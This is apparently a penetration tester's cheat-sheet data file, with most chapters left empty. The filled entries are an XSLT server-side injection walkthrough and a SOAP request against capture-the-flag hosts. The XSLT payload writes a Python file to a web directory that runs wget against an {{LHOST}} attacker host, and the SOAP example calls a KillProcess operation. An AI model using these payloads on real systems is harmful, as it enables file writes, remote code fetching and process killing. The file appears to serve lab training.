usefullCommandList["web_techniques"] = [
    {
        chapter: "1. Access Control & Authorization Bypass",
        chapter_commands: [
            // IDOR, privilege escalation, CORS misconfig, JWT manipulation, SSRF, path traversal
        ]
    },
    {
        chapter: "2. Injection Attacks",
        chapter_commands: [
            {
                title: "'xslt-injection' attack",
                explanation: "Use 'xslt-injection' to execute system commands, read files, write files and more",
                language: bash,
                command: "xslt-injection",
                command_variation: `##### REQUIREMENTS:
# The application must utilize XSLT transformations on user-supplied input without proper validation or sanitization

##### REFERENCE:
https://book.hacktricks.wiki/en/pentesting-web/xslt-server-side-injection-extensible-stylesheet-language-transformations.html?highlight=xslt%20injection#xslt-server-side-injection-extensible-stylesheet-languaje-transformations
https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/XSLT%20Injection/README.md

# VERSION TO LANGUAGE
https://repository.root-me.org/Exploitation%20-%20Web/EN%20-%20Abusing%20XSLT%20for%20practical%20attacks%20-%20Arnaboldi%20-%20IO%20Active.pdf
https://ine.com/blog/xslt-injections-for-dummies

##### DESCRIPTION:
# During the exploitation of the xslt injection vulnerability we must first determine the xslt processor and version. If we know the processor and version, we can then craft a malicious xslt file that exploits the vulnerability to achieve our desired outcome, e.g. command execution, file read/write, etc.

##### START EXPLOITATION
# 1. upload a malicious XSLT file to the server, e.g. 'malicious.xsl' with the following content. If required, also upload an associated .xml file, e.g. 'payload.xml' with the following content.

# -- START xslt-test.xsl -- #
<?xml version="1.0" encoding="UTF-8"?>
<html xsl:version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform" xmlns:php="http://php.net/xsl">
    <body>
        <br />Version: <xsl:value-of select="system-property('xsl:version')" />
        <br />Vendor: <xsl:value-of select="system-property('xsl:vendor')" />
        <br />Vendor URL: <xsl:value-of select="system-property('xsl:vendor-url')" />
    </body>
</html>
# -- END xslt-test.xsl -- #

# -- START associated .xml payload -- #
<?xml version="1.0" encoding="UTF-8"?>
<root>
    <name>test</name>
</root>
# -- END associated .xml payload -- #

# 2. based on the version and processor, craft a malicious XSLT file that exploits the vulnerability to achieve our desired outcome.
# - command execution
# - arbritrary file read
# - arbritrary file write

# in this case, we will write a file with malicious python content.
# -- START xslt-payload.xsl -- #
<?xml version="1.0" encoding="UTF-8"?>
<xsl:stylesheet xmlns:xsl="http://www.w3.org/1999/XSL/Transform" xmlns:exploit="http://exslt.org/common" extension-element-prefixes="exploit" version="1.0">
  <xsl:template match="/">
    <exploit:document href="/var/www/conversor.htb/scripts/test12.py" method="text">
import os
      
os.system("wget http://{{LHOST}}/test-python")
    </exploit:document>
  </xsl:template>
</xsl:stylesheet>
# -- END xslt-payload.xsl -- #

# -- START associated .xml payload -- #
<?xml version="1.0" encoding="UTF-8"?>
<root>
    <name>test</name>
</root>
# -- END associated .xml payload -- #

# 3. upload the file.
...

##### END EXPLOITATION`
            },
            // {
            //     title: "'<...>' attack",
            //     explanation: "Use '' to ...",
            //     language: bash,
            //     command: "",
            //     command_variation: `##### REQUIREMENTS:
            // <...>
            //
            // ##### REFERENCE:
            // <...>
            //
            // ##### DESCRIPTION:
            // <...>
            //
            // ##### START EXPLOITATION
            // <...>
            //
            // ##### END EXPLOITATION`
            // },
        ]
    },
    {
        chapter: "3. Authentication & Session Attacks",
        chapter_commands: [
            // Brute force, credential stuffing, session fixation, token theft, 2FA bypass, password reset abuse
        ]
    },
    {
        chapter: "4. File Inclusion & File Upload",
        chapter_commands: [
            // LFI, RFI, log poisoning, PHP wrappers, unrestricted file upload, web shells
        ]
    },
    {
        chapter: "5. Deserialization Attacks",
        chapter_commands: [
            // Java, PHP, Python, .NET deserialization, ysoserial, gadget chains
        ]
    },
    {
        chapter: "6. API & Web Service Attacks",
        chapter_commands: [
            // REST/GraphQL enumeration, mass assignment, rate limit bypass, API key leakage
        ]
    },
    {
        chapter: "7. Cryptographic & Transport Failures",
        chapter_commands: [
            // Weak TLS, padding oracle, hash length extension, insecure tokens
        ]
    },
    {
        chapter: "8. Miscellaneous",
        chapter_commands: [
            {
                title: "prepare SOAP request",
                explanation: "try to build a SOAP request and send it to the server, to check if the server is vulnerable to SOAP-based attacks",
                language: bash,
                command: "Prepare SOAP request",
                command_variation: `# SOAP Service Exploitation via WSDL

# 1. Read the WSDL Schema
# Key things to extract:
- Target namespace: -> "http://tempuri.org/"
- Endpoint URL: -> "http://overwatch.htb:8000/MonitorService"
- Operations: -> "StartMonitoring, StopMonitoring, KillProcess"
- Parameters: -> "KillProcess takes 'processName' (xs:string)"

# Example WSDL (trimmed):
<?xml version="1.0" encoding="utf-8"?>
<wsdl:definitions name="MonitoringService" targetNamespace="http://tempuri.org/">
  <wsdl:types>
    <xs:schema elementFormDefault="qualified" targetNamespace="http://tempuri.org/">

      # No parameters
      <xs:element name="StartMonitoring">
        <xs:complexType><xs:sequence /></xs:complexType>
      </xs:element>

      # No parameters
      <xs:element name="StopMonitoring">
        <xs:complexType><xs:sequence /></xs:complexType>
      </xs:element>

      # Takes 'processName' (string)
      <xs:element name="KillProcess">
        <xs:complexType>
          <xs:sequence>
            <xs:element minOccurs="0" name="processName" nillable="true" type="xs:string" />
          </xs:sequence>
        </xs:complexType>
      </xs:element>

      # Response elements omitted for brevity
    </xs:schema>
  </wsdl:types>
  # ... bindings ... 
  <wsdl:service name="MonitoringService">
    <wsdl:port name="BasicHttpBinding_IMonitoringService" binding="tns:BasicHttpBinding_IMonitoringService">
      <soap:address location="http://overwatch.htb:8000/MonitorService" />
    </wsdl:port>
  </wsdl:service>
</wsdl:definitions>


# 2. Build the SOAP Request
# Template structure:
<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope
  xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"
  xmlns:tns="http://tempuri.org/">                           # targetNamespace from WSDL
  <soap:Body>
    <tns:OperationName>                                            # method name from WSDL
      <tns:paramName>value</tns:paramName>    # parameters from xs:sequence
    </tns:OperationName>
  </soap:Body>
</soap:Envelope>

# Concrete example -- KillProcess("notepad.exe"):
<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope
  xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"
  xmlns:tns="http://tempuri.org/">
  <soap:Body>
    <tns:KillProcess>
      <tns:processName>notepad.exe</tns:processName>
    </tns:KillProcess>
  </soap:Body>
</soap:Envelope>

# 3. Send the request
SOAPAction header format: "http://tempuri.org/IMonitoringService/<OperationName>"
                                                       ^-- namespace            ^-- interface         ^-- method

# PowerShell : Invoke-WebRequest
(Invoke-WebRequest -Uri "http://overwatch.htb:8000/MonitorService" -Method POST -Headers @{"Content-Type"="text/xml";"SOAPAction"='"http://tempuri.org/IMonitoringService/KillProcess"'} -Body '<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:tns="http://tempuri.org/"><soap:Body><tns:KillProcess><tns:processName>notepad.exe</tns:processName></tns:KillProcess></soap:Body></soap:Envelope>' -UseBasicParsing).Content
`
            },
        ]
    },
];